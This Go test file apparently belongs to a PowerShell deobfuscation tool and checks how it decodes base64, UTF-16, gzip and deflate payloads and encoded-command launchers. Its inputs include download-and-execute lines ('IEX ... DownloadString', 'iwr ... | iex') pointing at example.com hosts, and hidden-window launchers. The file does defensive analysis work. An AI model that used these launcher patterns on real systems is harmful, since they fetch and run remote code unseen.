package unmask

import (
	"bytes"
	"compress/flate"
	"compress/gzip"
	"encoding/base64"
	"io"
	"runtime"
	"slices"
	"strings"
	"testing"
	"unicode/utf16"
)

// TestPayloadBehindBlob: what decodes to no text does not hide what follows.
func TestPayloadBehindBlob(t *testing.T) {
	lit := func(b []byte) string {
		return "[Convert]::FromBase64String('" + base64.StdEncoding.EncodeToString(b) + "')"
	}
	binary := []byte("\x00\x01\xfe\xff\x90\x91\x92\x93\x00\x01\xfe\xff")
	const text = "iwr http://a.example.com/x"
	enc := encodedCommandScript(text)
	enc = enc[strings.LastIndexByte(enc, ' ')+1:]
	for _, src := range []string{
		"$k=" + lit(binary) + "; $z=" + lit([]byte(text)),
		"$k=" + lit([]byte("\x01\x00\x02\x00\x03\x00\x00\x00\x04\x00")) + "; $z=" + lit([]byte(text)), // no UTF-16 either
		"$j='FromBase64String(''=AAA'')'; $z=" + lit([]byte(text)),
		"$k=" + lit(binary) + "; $z=" + lit(deflated(t, []byte(text))) + " # IO.Compression.DeflateStream",
		"foo -e " + base64.StdEncoding.EncodeToString(binary) + "; bar -enc " + enc,
		"foo -e Something -enc " + enc,
	} {
		if r := Run(src, Options{}); last(r) != text {
			t.Errorf("Run(%q)\n%s", src, layersOf(r))
		}
	}
}

// TestManyBlobs: many payloads that fail, or what they inflate to, are not
// much work, which what is allocated for them tells.
func TestManyBlobs(t *testing.T) {
	bomb := base64.StdEncoding.EncodeToString(deflated(t, make([]byte, inflateLimit)))
	var zipped bytes.Buffer
	zw := gzip.NewWriter(&zipped)
	if _, err := zw.Write(make([]byte, inflateLimit)); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	gzipBomb := base64.StdEncoding.EncodeToString(zipped.Bytes())
	for _, unit := range []string{
		"FromBase64String('" + gzipBomb + "');Compression;",
		"FromBase64String('" + bomb + "');Compression;", "FromBase64String('AAEC');Compression;", "FromBase64String('AAEC');",
		"FromBase64String('=AAA');", " -e AAECAwQF", " -e =AAAAAAA",
	} {
		src := strings.Repeat(unit, 1<<20/len(unit))
		var before, after runtime.MemStats
		runtime.ReadMemStats(&before)
		base64Literal(src)
		encodedCommand(src)
		runtime.ReadMemStats(&after)
		if n := (after.TotalAlloc - before.TotalAlloc) >> 20; n > 256 {
			t.Errorf("%.40q: %d MB", unit, n)
		}
	}
}

func deflated(t *testing.T, b []byte) []byte {
	t.Helper()
	var out bytes.Buffer
	w, err := flate.NewWriter(&out, flate.BestCompression)
	if err != nil {
		t.Fatal(err)
	}
	if _, err = w.Write(b); err != nil {
		t.Fatal(err)
	}
	if err = w.Close(); err != nil {
		t.Fatal(err)
	}
	return out.Bytes()
}

func utf16Base64(s string) string {
	var b []byte
	for _, u := range utf16.Encode([]rune(s)) {
		b = append(b, byte(u), byte(u>>8))
	}
	return base64.StdEncoding.EncodeToString(b)
}

func TestTextWithMarks(t *testing.T) {
	lit := func(b64 string) string {
		return "[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('" + b64 + "'))"
	}
	plain := func(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }
	for src, want := range map[string]string{
		"foo $q " + lit(utf16Base64("\ufeffcls")):                          "cls",
		"foo $q " + lit(utf16Base64("dir\x00")):                            "dir",
		"foo $q " + lit(utf16Base64("cmd.exe\x00")):                        "cmd.exe",
		"foo $q " + lit(utf16Base64("a.example.com\x00\x00")):              "a.example.com",
		"foo $q " + lit(plain("\ufeffcls")):                                "cls",
		"foo $q " + lit(plain("dir\x00\x00")):                              "dir",
		"foo $q " + lit(plain("http://a.example.com/x\x00")):               "http://a.example.com/x",
		"foo -enc " + utf16Base64("\ufeffcls;dir"):                         "cls;dir",
		"foo -enc " + utf16Base64("cmd.exe\x00"):                           "cmd.exe",
		"try{foo ((" + numbers("dir c:\x00", 0) + ")|%{[char]$_})}catch{}": "dir c:",
	} {
		r := Run(src, Options{})
		if last(r) != want {
			t.Errorf("Run(%q)\n%s\nwant %q", src, layersOf(r), want)
		}
		for _, i := range r.IOCs {
			if strings.ContainsAny(i.Value, "\x00\ufeff") {
				t.Errorf("Run(%q): indicator %q", src, i.Value)
			}
		}
	}
	for _, src := range []string{"foo $q " + lit(utf16Base64("\x00\x00\x00")), "foo -enc " + utf16Base64("\ufeff\x00\x00\x00")} {
		if r := Run(src, Options{}); len(r.Layers) != 0 {
			t.Errorf("Run(%q): %s", src, layersOf(r))
		}
	}
}

func TestEncodedCommandInAnyScript(t *testing.T) {
	for _, text := range []string{
		"Write-Host 'Привет, это довольно длинное сообщение для вас'", "echo 你好世界这是一条相当长的消息用于测试", "# Çalıştır\ndir",
	} {
		if r := Run("foo -enc "+utf16Base64(text), Options{}); last(r) != text {
			t.Errorf("%q\n%s", text, layersOf(r))
		}
	}
	// Any six bytes make three characters, often Chinese ones.
	for _, src := range []string{"grep -e password file", "foo -enc deadbeefcafe", "foo -e abcdefghijklmnop"} {
		if r := Run(src, Options{}); len(r.Layers) != 0 {
			t.Errorf("Run(%q): %s", src, layersOf(r))
		}
	}
}

const listed = "iwr http://a.example.com/x -OutFile y"

// all is every layer of a Run of src, a line each.
func all(src string) string {
	var out []string
	for _, l := range Run(src, Options{}).Layers {
		out = append(out, l.Output)
	}
	return strings.Join(out, "\n")
}

// TestBase64CutOff: what is left of base64 that a log cut off is decoded,
// wherever the cut is, and shows nothing that the text does not begin with.
func TestBase64CutOff(t *testing.T) {
	const script = "IEX (New-Object Net.WebClient).DownloadString('http://example.com/ü😀/a.ps1'); Write-Output 'done, 12345'"
	var zipped, deflated bytes.Buffer
	fw, err := flate.NewWriter(&deflated, flate.BestCompression)
	if err != nil {
		t.Fatal(err)
	}
	for _, w := range []io.WriteCloser{gzip.NewWriter(&zipped), fw} {
		if _, err := w.Write([]byte(script)); err != nil {
			t.Fatal(err)
		}
		if err := w.Close(); err != nil {
			t.Fatal(err)
		}
	}
	wide := utf16Base64(script)
	for _, tt := range []struct {
		name, before, payload, technique string
		least                            int // how many characters of base64 are enough
	}{
		{"command", "powershell -nop -w hidden -enc ", wide, "encoded-command (cut off)", 24},
		{"command in cmd", `cmd /c "powershell -nop -enc `, wide, "encoded-command (cut off)", 24},
		{"log line", "CommandLine: powershell.exe -EncodedCommand ", wide, "encoded-command (cut off)", 24},
		{"utf-16", "iex ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('", wide, "base64 (utf-16le, cut off)", 24},
		{"utf-8", `iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("`, base64.StdEncoding.EncodeToString([]byte(script)), "base64 (utf-8, cut off)", 12},
		{"gzip", "$m=[IO.MemoryStream][Convert]::FromBase64String('", base64.StdEncoding.EncodeToString(zipped.Bytes()), "base64 (gzip, cut off)", 60},
		{"gzip in a stream", "$s=New-Object IO.Compression.GzipStream([IO.MemoryStream][Convert]::FromBase64String('", base64.StdEncoding.EncodeToString(zipped.Bytes()), "base64 (gzip, cut off)", 60},
		{"deflate", "$s=New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('", base64.StdEncoding.EncodeToString(deflated.Bytes()), "base64 (deflate, cut off)", 60},
	} {
		for n := range len(tt.payload) {
			r := Run(tt.before+tt.payload[:n], Options{MaxDepth: 3})
			found, named := false, false
			for _, l := range r.Layers {
				if strings.HasPrefix(l.Technique, "launcher") || strings.HasPrefix(l.Technique, "fold") || strings.HasPrefix(l.Technique, "iex") {
					continue
				}
				if !found && !strings.HasPrefix(script, l.Output) {
					t.Errorf("%s, %d characters: %s gives %q", tt.name, n, l.Technique, l.Output)
				}
				found = true
				named = named || l.Technique == tt.technique
			}
			// Where the cut leaves whole characters, nothing shows it.
			if n >= tt.least && (!found || !named && n%8 != 0) {
				t.Errorf("%s, %d characters: layers %s", tt.name, n, layersOf(r))
			}
		}
	}
	// The code that inflates it is missing here, but gzip begins like nothing else.
	src := "$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String('" + base64.StdEncoding.EncodeToString(zipped.Bytes()) + "'));IEX (New-Obj"
	if r := Run(src, Options{}); len(r.Layers) == 0 || r.Layers[0] != (Layer{"base64 (gzip)", script}) {
		t.Errorf("cut behind the literal: layers %s", layersOf(r))
	}
}

// TestBase64Broken: base64 with an end that is no cut stays as it is.
func TestBase64Broken(t *testing.T) {
	wide := utf16Base64("Write-Output 'hello there'")
	for _, src := range []string{
		"[Convert]::FromBase64String('" + wide[:33] + "')",
		"[Convert]::FromBase64String('TVqQ", "[Convert]::FromBase64String('TVo", "[Convert]::FromBase64String('/OiCAAAAYInlMcBk",
		// Bytes that are xored, with a key that is cut off.
		"$b=[Convert]::FromBase64String('amZ7AwttRlQObEFJRkBXA21GVw10RkFgT0pGTVcKDWdMVE1PTEJHcFdRSk",
		"[Convert]::FromBase64String('", "powershell -enc ", "grep -e password", "foo -enc deadbeefcafe1", "robocopy C:\\a D:\\b /e abcdefghijk",
	} {
		if r := Run(src, Options{}); len(r.Layers) != 0 {
			t.Errorf("Run(%q): %s", src, layersOf(r))
		}
	}
}

// TestEncodedCommandSpellings: PowerShell takes any beginning of the name, with
// a - or a /, and the base64 may be in quotes or in a variable.
func TestEncodedCommandSpellings(t *testing.T) {
	const script = "iwr http://example.com/m.ps1 | iex"
	enc := utf16Base64(script)
	for n := 1; n <= len("encodedcommand"); n++ {
		for _, dash := range []string{"-", "/", "\u2013"} {
			for _, src := range []string{"start-it powershell %s " + enc, `foo "powershell %s ` + enc + `" bar`, "$b='" + enc + "';powershell -nop %s $b"} {
				src = strings.Replace(src, "%s", dash+"EncodedCommand"[:n], 1)
				if r := Run(src, Options{}); !slices.ContainsFunc(r.Layers, func(l Layer) bool { return l == Layer{"encoded-command (utf-16le)", script} }) {
					t.Errorf("Run(%q): %s", src, layersOf(r))
				}
			}
		}
	}
	for _, src := range []string{
		"powershell -enc '" + enc + "'", `powershell -ec "` + enc + `"`, "foo 'powershell' '-enc' '" + enc + "'",
		"Start-Process powershell -ArgumentList '-nop','-enc','" + enc + "'", `saps powershell "-nop", "-encod", "` + enc + `"`,
		`{"CommandLine":"foo.exe powershell -enc \"` + enc + `\""}`,
		"$b = '" + enc + "'\nif ($x) { powershell -w hidden -enc $b }", "[string]$b=\"" + enc + "\"; & powershell /e \"$b\" -nop",
		"$b='" + enc + "'; Start-Process powershell -ArgumentList \"-nop -enc $b\"", "$b='" + enc + "'; Start-Process powershell \"-enc $b -w hidden\"; foo $x",
		"function f($c) { powershell -enc $c }; f '" + enc + "'",
	} {
		if r := Run(src, Options{}); !slices.ContainsFunc(r.Layers, func(l Layer) bool { return l == Layer{"encoded-command (utf-16le)", script} }) {
			t.Errorf("Run(%q): %s", src, layersOf(r))
		}
	}
	for _, src := range []string{
		// Other parameters, and variables that may hold something else.
		"foo -ep " + enc, "foo -encoding " + enc, "foo -encodedcommands " + enc, "foo-enc " + enc,
		"$b='" + enc + "'; $b=$b.Replace('A','B'); powershell -enc $b", "$b='" + enc + "'; $b+='QQA='; powershell -enc $b",
		"$b='" + enc + "'; Set-Variable $n 1; powershell -enc $b", "$b='" + enc + "'; powershell -ep $b", "$b='deadbeefcafe'; foo -e $b",
	} {
		if r := Run(src, Options{}); slices.ContainsFunc(r.Layers, func(l Layer) bool { return strings.HasPrefix(l.Technique, "encoded") }) {
			t.Errorf("Run(%q): %s", src, layersOf(r))
		}
	}
}
